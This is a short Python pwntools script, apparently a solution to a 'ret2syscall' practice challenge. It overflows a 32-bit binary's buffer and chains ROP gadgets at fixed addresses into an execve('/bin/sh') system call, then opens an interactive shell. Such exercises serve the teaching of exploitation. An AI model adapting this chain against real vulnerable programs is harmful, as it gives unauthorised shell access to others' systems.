#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2syscall：用 gadget 拼出 execve("/bin/sh", NULL, NULL)"""
from pwn import *

context(arch='i386', os='linux', log_level='info')

BIN = './ret2syscall'
elf = ELF(BIN, checksec=False)

OFFSET = 104

POP_EDX_XOR_EAX_POP_EDI = 0x08094f25   # pop edx ; xor eax,eax ; pop edi ; ret
POP_ECX_ADD_AL_RET      = 0x0805e91f   # pop ecx ; add al,0xf6 ; ret
POP_EAX_RET             = 0x080b451a   # pop eax ; ret
POP_EBX_RET             = 0x08049022   # pop ebx ; ret
INT_0X80                = 0x08049bda   # int 0x80
BINSH                   = elf.symbols['binsh']


def build_payload():
    return flat(
        b'A' * OFFSET,
        POP_EDX_XOR_EAX_POP_EDI, 0, 0xDEADBEEF,
        POP_ECX_ADD_AL_RET, 0,
        POP_EAX_RET, 0xB,
        POP_EBX_RET, BINSH,
        INT_0X80,
    )


def main():
    p = process(BIN)
    p.recvuntil(b'ROP')
    p.sendline(build_payload())
    p.success(f'execve("{BINSH:#x}", NULL, NULL)')
    p.interactive()


if __name__ == '__main__':
    main()